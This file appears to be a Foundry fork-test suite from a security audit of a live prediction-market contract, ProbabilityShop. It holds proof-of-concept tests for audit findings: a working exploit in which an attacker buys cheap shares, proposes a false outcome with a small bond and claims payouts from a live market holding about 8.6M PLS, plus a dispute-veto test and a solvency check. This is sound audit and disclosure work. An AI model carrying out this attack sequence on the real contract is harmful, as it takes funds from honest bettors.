// SPDX-License-Identifier: UNLICENSED
pragma solidity 0.8.20;

import "./Base.t.sol";

interface IProbabilityShop {
    function marketCount() external view returns (uint256);
    function requiredBond(uint256 marketId) external view returns (uint256);
    function buyShares(uint256 marketId, bool side, uint256 minSharesOut, address referrer) external payable;
    function proposeOutcome(uint256 marketId, bool outcome) external payable;
    function disputeProposal(uint256 marketId) external payable;
    function finalizeProposal(uint256 marketId) external;
    function claim(uint256 marketId) external;
    function claimBond() external;
    function claimAbandoned(uint256 marketId) external;
    function previewClaim(uint256 marketId, address user) external view returns (uint256, uint256, uint256);
    function totalPoolLiabilities() external view returns (uint256);
    function totalBondLiabilities() external view returns (uint256);
    function totalProtocolFees() external view returns (uint256);
    function totalReferralLiabilities() external view returns (uint256);
    function markets(uint256 marketId) external view returns (
        string memory, string memory, string memory, uint8, address,
        uint256, uint256, bool, bool, bool, uint256,
        uint256, uint256, uint256, uint256, uint256, uint256, uint256,
        address, bool, uint256, uint256, bool, bool, uint256, bool,
        uint256, uint256, uint256, uint256, uint256, bool
    );
}

contract ProbabilityShopTest is ForkBase {
    // PUB-H-01: On live Market 0 (~8.6M PLS), an attacker buys cheap shares on one side,
    // proposes that outcome after resolutionDeadline with 1% bond, and finalizes after 24h if undisputed.
    function test_PUB_H01_undisputedFalseOutcome() public {
        IProbabilityShop ps = IProbabilityShop(PSHOP);
        address attacker = makeAddr("attacker");

        (, , , , , uint256 betDeadline, uint256 resDeadline, bool resolved, , bool voided, ,
         uint256 yesPool, uint256 noPool, , , , , , , , , , , , , , , , , uint256 remBal, , ) = ps.markets(0);
        assertFalse(resolved);
        assertFalse(voided);
        console2.log("Market 0 remBal (PLS):", remBal / 1e18);
        console2.log("Market 0 yesPool (PLS):", yesPool / 1e18, "noPool (PLS):", noPool / 1e18);

        // Attacker bets 5,000 PLS on YES (the 9% underdog side) before bettingDeadline
        vm.deal(attacker, 500_000 ether);
        vm.warp(betDeadline - 10);
        vm.prank(attacker);
        ps.buyShares{value: 5_000 ether}(0, true, 0, address(0));

        uint256 bond = ps.requiredBond(0);
        console2.log("Required bond (PLS):", bond / 1e18);

        // Advance past resolutionDeadline and propose FALSE outcome (outcome = true)
        vm.warp(resDeadline + 1);
        vm.prank(attacker);
        ps.proposeOutcome{value: bond}(0, true);

        // If nobody disputes within 24h, attacker finalizes and claims
        vm.warp(resDeadline + 1 + 24 hours + 1);
        ps.finalizeProposal(0);

        uint256 balBefore = attacker.balance;
        vm.prank(attacker);
        ps.claim(0);
        vm.prank(attacker);
        ps.claimBond();
        uint256 balAfter = attacker.balance;

        uint256 payout = balAfter - balBefore - bond;
        console2.log("Attacker payout from false outcome (PLS):", payout / 1e18);
        assertGt(payout, 5_000 ether, "Attacker profits from undisputed false outcome");
    }

    // PUB-M-05: A single bond-sized dispute vetoes optimistic resolution and forces resolver settlement
    // (or 90-day abandonment if resolver does not act).
    function test_PUB_M05_singleDisputeVetoesOptimistic() public {
        IProbabilityShop ps = IProbabilityShop(PSHOP);
        address honestProposer = makeAddr("honestProposer");
        address disputer = makeAddr("disputer");

        (, , , , , , uint256 resDeadline, , , , , , , , , , , , , , , , , , , , , , , , , ) = ps.markets(0);
        uint256 bond = ps.requiredBond(0);
        vm.deal(honestProposer, bond + 1 ether);
        vm.deal(disputer, bond + 1 ether);

        vm.warp(resDeadline + 1);
        vm.prank(honestProposer);
        ps.proposeOutcome{value: bond}(0, true);

        // Single disputer posts 1x bond -> optimistic finalization permanently blocked
        vm.prank(disputer);
        ps.disputeProposal{value: bond}(0);

        vm.warp(resDeadline + 1 + 24 hours + 1);
        vm.expectRevert(); // ProposalDisputedErr
        ps.finalizeProposal(0);
    }

    // Solvency invariant on live state at block 28182196
    function test_PUB_solvencyInvariantLive() public view {
        IProbabilityShop ps = IProbabilityShop(PSHOP);
        uint256 liab = ps.totalPoolLiabilities()
            + ps.totalBondLiabilities()
            + ps.totalProtocolFees()
            + ps.totalReferralLiabilities();
        console2.log("PSHOP balance (wei):", PSHOP.balance);
        console2.log("PSHOP totalLiabilities (wei):", liab);
        assertEq(PSHOP.balance, liab, "Live balance matches tracked liabilities to the wei");
    }
}

